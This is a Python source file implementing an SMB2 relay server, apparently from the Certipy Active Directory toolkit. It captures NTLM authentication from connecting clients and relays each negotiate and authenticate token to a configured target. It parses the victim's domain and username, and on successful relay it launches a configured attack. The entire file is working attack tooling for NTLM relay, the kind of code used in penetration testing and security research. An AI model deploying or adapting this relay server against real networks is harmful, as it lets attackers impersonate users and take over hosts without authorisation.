"""
SMBRelayServer — NTLM relay SMB server.

Replaces impacket.examples.ntlmrelayx.servers.SMBRelayServer.

This is a minimal SMB2 server that:
1. Accepts incoming SMB connections on the configured port
2. Captures NTLM authentication tokens during NEGOTIATE/SESSION_SETUP
3. Relays the tokens to the configured target
4. Triggers the configured attack upon successful authentication
"""

import logging
import os
import socket
import struct
import threading
from typing import Any, Callable, Dict, List, Optional, Tuple

from certipy.lib.protocol.ntlm.messages import NTLMAuthChallenge, NTLMAuthChallengeResponse
from certipy.lib.protocol.spnego.tokens import (
    SPNEGO_NegTokenInit,
    SPNEGO_NegTokenResp,
    OID_NTLMSSP,
    build_neg_token_init,
    build_neg_token_resp,
)

LOG = logging.getLogger("certipy.relay")

# SMB2 constants
SMB2_MAGIC = b"\xFE\x53\x4D\x42"
SMB2_NEGOTIATE = 0x0000
SMB2_SESSION_SETUP = 0x0001

# SMB2 Negotiate Response status
STATUS_SUCCESS = 0x00000000
STATUS_MORE_PROCESSING_REQUIRED = 0xC0000016


class SMBRelayServer(threading.Thread):
    """
    SMB relay server that captures and relays NTLM authentication.

    Usage:
        config = NTLMRelayxConfig()
        config.setListeningPort(445)
        config.setInterfaceIp("0.0.0.0")
        server = SMBRelayServer(config)
        server.start()
    """

    def __init__(self, config: Any):
        threading.Thread.__init__(self)
        self.daemon = True
        self.config = config
        self._running = False
        self._sock: Optional[socket.socket] = None

    def run(self) -> None:
        """Main server loop — accept connections and handle SMB relay."""
        self._running = True
        self._sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)

        try:
            self._sock.bind((self.config.interfaceIp, self.config.listeningPort))
        except OSError as e:
            LOG.error(f"Failed to bind to {self.config.interfaceIp}:{self.config.listeningPort}: {e}")
            return

        self._sock.listen(10)
        self._sock.settimeout(1.0)

        while self._running:
            try:
                client_sock, addr = self._sock.accept()
                LOG.info(f"Received connection from {addr[0]}:{addr[1]}")
                handler = SMBRelayHandler(client_sock, addr, self.config)
                handler.start()
            except socket.timeout:
                continue
            except Exception as e:
                if self._running:
                    LOG.error(f"Error accepting connection: {e}")

    def stop(self) -> None:
        self._running = False
        if self._sock:
            try:
                self._sock.close()
            except Exception:
                pass


class SMBRelayHandler(threading.Thread):
    """Handles a single SMB relay connection."""

    def __init__(self, sock: socket.socket, addr: Tuple[str, int], config: Any):
        threading.Thread.__init__(self)
        self.daemon = True
        self.sock = sock
        self.addr = addr
        self.config = config

    def run(self) -> None:
        try:
            self._handle()
        except Exception as e:
            LOG.debug(f"Handler error from {self.addr}: {e}")
        finally:
            try:
                self.sock.close()
            except Exception:
                pass

    def _recv_smb(self) -> bytes:
        """Receive a NetBIOS-framed SMB message."""
        hdr = b""
        while len(hdr) < 4:
            chunk = self.sock.recv(4 - len(hdr))
            if not chunk:
                raise ConnectionError("Connection closed")
            hdr += chunk
        length = struct.unpack(">I", hdr)[0] & 0x00FFFFFF
        data = b""
        while len(data) < length:
            chunk = self.sock.recv(length - len(data))
            if not chunk:
                raise ConnectionError("Connection closed")
            data += chunk
        return data

    def _send_smb(self, data: bytes) -> None:
        """Send a NetBIOS-framed SMB message."""
        length = len(data)
        frame = struct.pack(">I", length)
        self.sock.sendall(frame + data)

    def _handle(self) -> None:
        """Main relay handler: negotiate → relay → attack."""
        # Step 1: Receive SMB Negotiate
        data = self._recv_smb()
        if len(data) < 4 or data[:4] != SMB2_MAGIC:
            # Might be SMB1 — send SMB1 negotiate response pointing to SMB2
            self._handle_smb1_negotiate(data)
            data = self._recv_smb()
            if len(data) < 4 or data[:4] != SMB2_MAGIC:
                LOG.debug("Client did not upgrade to SMB2")
                return

        # Parse SMB2 header
        msg_id = struct.unpack_from("<Q", data, 24)[0]

        # Step 2: Send Negotiate Response
        negotiate_resp = self._build_negotiate_response(msg_id)
        self._send_smb(negotiate_resp)

        # Step 3: Receive Session Setup (Type 1 — NTLM Negotiate)
        data = self._recv_smb()
        if len(data) < 64:
            return

        command = struct.unpack_from("<H", data, 12)[0]
        if command != SMB2_SESSION_SETUP:
            LOG.debug(f"Expected SESSION_SETUP, got command {command}")
            return

        msg_id = struct.unpack_from("<Q", data, 24)[0]

        # Extract SPNEGO/NTLM token from Session Setup
        ss_offset = 64  # SMB2 header size
        # Session Setup request: StructureSize(2) + Flags(1) + SecurityMode(1) +
        # Capabilities(4) + Channel(4) + SecurityBufferOffset(2) + SecurityBufferLength(2) + PreviousSessionId(8)
        if len(data) < ss_offset + 24:
            return
        sec_buf_offset = struct.unpack_from("<H", data, ss_offset + 12)[0]
        sec_buf_length = struct.unpack_from("<H", data, ss_offset + 14)[0]
        sec_blob = data[sec_buf_offset:sec_buf_offset + sec_buf_length]

        # Get target from config
        target = self.config.targets.getTarget() if self.config.targets else None
        if target is None:
            LOG.error("No relay target configured")
            return

        # Determine protocol and get client factory
        scheme = getattr(target, "scheme", "HTTP")
        client_factory = self.config.protocolClients.get(scheme)
        if client_factory is None:
            LOG.error(f"No protocol client for scheme {scheme}")
            return

        # Create relay client
        relay_client = client_factory(self.config, target)
        try:
            relay_client.initConnection()
        except Exception as e:
            LOG.error(f"Failed to init relay connection: {e}")
            return

        # Relay Type 1 (NTLM Negotiate)
        challenge = relay_client.sendNegotiate(sec_blob)
        if challenge is None:
            LOG.error("Failed to get NTLM challenge from target")
            return

        # Build challenge response
        if isinstance(challenge, NTLMAuthChallenge):
            challenge_bytes = challenge.getData()
        elif isinstance(challenge, bytes):
            challenge_bytes = challenge
        else:
            challenge_bytes = bytes(challenge)

        # Wrap in SPNEGO NegTokenResp
        spnego_resp = build_neg_token_resp(
            neg_state=1,  # accept-incomplete
            response_token=challenge_bytes,
        )

        # Send Session Setup Response (STATUS_MORE_PROCESSING_REQUIRED)
        ss_resp = self._build_session_setup_response(msg_id, spnego_resp, STATUS_MORE_PROCESSING_REQUIRED)
        self._send_smb(ss_resp)

        # Step 4: Receive Session Setup (Type 3 — NTLM Authenticate)
        data = self._recv_smb()
        if len(data) < 64:
            return

        msg_id = struct.unpack_from("<Q", data, 24)[0]

        ss_offset = 64
        sec_buf_offset = struct.unpack_from("<H", data, ss_offset + 12)[0]
        sec_buf_length = struct.unpack_from("<H", data, ss_offset + 14)[0]
        auth_blob = data[sec_buf_offset:sec_buf_offset + sec_buf_length]

        # Relay Type 3 (NTLM Authenticate)
        result, status = relay_client.sendAuth(auth_blob)

        if status != 0:  # STATUS_SUCCESS
            LOG.error("Relay authentication failed")
            # Send Session Setup failure
            fail_resp = self._build_session_setup_response(msg_id, b"", 0xC000006D)  # STATUS_LOGON_FAILURE
            self._send_smb(fail_resp)
            return

        # Authentication succeeded
        LOG.info("Relay authentication succeeded!")

        # Send success response
        success_resp = self._build_session_setup_response(msg_id, b"", STATUS_SUCCESS)
        self._send_smb(success_resp)

        # Parse username from auth blob for the attack
        username = self._extract_username(auth_blob)

        # Launch attack
        attack_factory = self.config.attacks.get(scheme)
        if attack_factory:
            attack = attack_factory(self.config, relay_client, username, target, relay_client)
            attack.start()

    def _extract_username(self, auth_blob: bytes) -> str:
        """Extract domain/username from NTLM auth or SPNEGO wrapper."""
        try:
            if auth_blob and auth_blob[0] == SPNEGO_NegTokenResp.SPNEGO_NEG_TOKEN_RESP:
                resp = SPNEGO_NegTokenResp(auth_blob)
                token = resp["ResponseToken"]
            else:
                token = auth_blob

            if token and token[:7] == b"NTLMSSP":
                # Parse AUTHENTICATE_MESSAGE
                # Domain at offset 28: len(H), maxlen(H), offset(L)
                # User at offset 36: len(H), maxlen(H), offset(L)
                if len(token) >= 44:
                    domain_len = struct.unpack_from("<H", token, 28)[0]
                    domain_off = struct.unpack_from("<I", token, 32)[0]
                    user_len = struct.unpack_from("<H", token, 36)[0]
                    user_off = struct.unpack_from("<I", token, 40)[0]
                    domain = token[domain_off:domain_off + domain_len].decode("utf-16-le", errors="replace")
                    user = token[user_off:user_off + user_len].decode("utf-16-le", errors="replace")
                    return f"{domain}/{user}"
        except Exception:
            pass
        return "UNKNOWN/UNKNOWN"

    def _handle_smb1_negotiate(self, data: bytes) -> None:
        """Send SMB1 negotiate response to redirect client to SMB2."""
        # Minimal SMB1 response indicating SMB2 support
        resp = b"\xff\x53\x4d\x42"  # SMB1 magic
        resp += b"\x72"              # SMB_COM_NEGOTIATE
        resp += b"\x00\x00\x00\x00" # Status
        resp += b"\x88"              # Flags
        resp += b"\x01\xc8"          # Flags2
        resp += b"\x00" * 12        # Padding
        resp += b"\x00\x00"         # TID
        resp += b"\x00\x00"         # PID
        resp += b"\x00\x00"         # UID
        resp += b"\x00\x00"         # MID
        # Word count = 1 (selected dialect)
        resp += b"\x01"
        resp += struct.pack("<H", 0xFFFF)  # Dialect = 0xFFFF (SMB2)
        resp += b"\x00\x00"               # ByteCount = 0
        self._send_smb(resp)

    def _build_negotiate_response(self, msg_id: int) -> bytes:
        """Build SMB2 NEGOTIATE response."""
        # SMB2 header
        hdr = SMB2_MAGIC
        hdr += struct.pack("<H", 64)         # StructureSize
        hdr += struct.pack("<H", 0)          # CreditCharge
        hdr += struct.pack("<I", 0)          # Status
        hdr += struct.pack("<H", SMB2_NEGOTIATE)  # Command
        hdr += struct.pack("<H", 1)          # CreditResponse
        hdr += struct.pack("<I", 0x01)       # Flags (SERVER_TO_REDIR)
        hdr += struct.pack("<I", 0)          # NextCommand
        hdr += struct.pack("<Q", msg_id)     # MessageId
        hdr += struct.pack("<I", 0)          # Reserved
        hdr += struct.pack("<I", 0)          # TreeId
        hdr += struct.pack("<Q", 0)          # SessionId
        hdr += b"\x00" * 16                  # Signature

        # Negotiate Response body
        body = struct.pack("<H", 65)         # StructureSize
        body += struct.pack("<H", 1)         # SecurityMode (signing enabled)
        body += struct.pack("<H", 0x0300)    # DialectRevision (SMB 3.0.0)
        body += struct.pack("<H", 0)         # NegotiateContextCount
        body += os.urandom(16)               # ServerGuid
        body += struct.pack("<I", 0x07)      # Capabilities
        body += struct.pack("<I", 1048576)   # MaxTransactSize
        body += struct.pack("<I", 1048576)   # MaxReadSize
        body += struct.pack("<I", 1048576)   # MaxWriteSize
        body += struct.pack("<Q", 0)         # SystemTime
        body += struct.pack("<Q", 0)         # ServerStartTime
        sec_buf_offset = 64 + len(body) + 4  # + SecurityBufferOffset/Length fields
        # Empty security buffer for now (SPNEGO will be in Session Setup)
        body += struct.pack("<H", 128)       # SecurityBufferOffset (from start)
        body += struct.pack("<H", 0)         # SecurityBufferLength
        body += struct.pack("<I", 0)         # NegotiateContextOffset

        return hdr + body

    def _build_session_setup_response(
        self, msg_id: int, sec_blob: bytes, status: int
    ) -> bytes:
        """Build SMB2 SESSION_SETUP response."""
        # SMB2 header
        hdr = SMB2_MAGIC
        hdr += struct.pack("<H", 64)             # StructureSize
        hdr += struct.pack("<H", 0)              # CreditCharge
        hdr += struct.pack("<I", status)         # Status
        hdr += struct.pack("<H", SMB2_SESSION_SETUP)  # Command
        hdr += struct.pack("<H", 1)              # CreditResponse
        hdr += struct.pack("<I", 0x01)           # Flags
        hdr += struct.pack("<I", 0)              # NextCommand
        hdr += struct.pack("<Q", msg_id)         # MessageId
        hdr += struct.pack("<I", 0)              # Reserved
        hdr += struct.pack("<I", 0)              # TreeId
        hdr += struct.pack("<Q", 0x100000000)    # SessionId
        hdr += b"\x00" * 16                      # Signature

        # Session Setup Response body
        body = struct.pack("<H", 9)              # StructureSize
        body += struct.pack("<H", 0)             # SessionFlags
        sec_offset = 64 + 8                       # header + body before sec blob
        body += struct.pack("<H", sec_offset)    # SecurityBufferOffset
        body += struct.pack("<H", len(sec_blob)) # SecurityBufferLength
        body += sec_blob

        return hdr + body
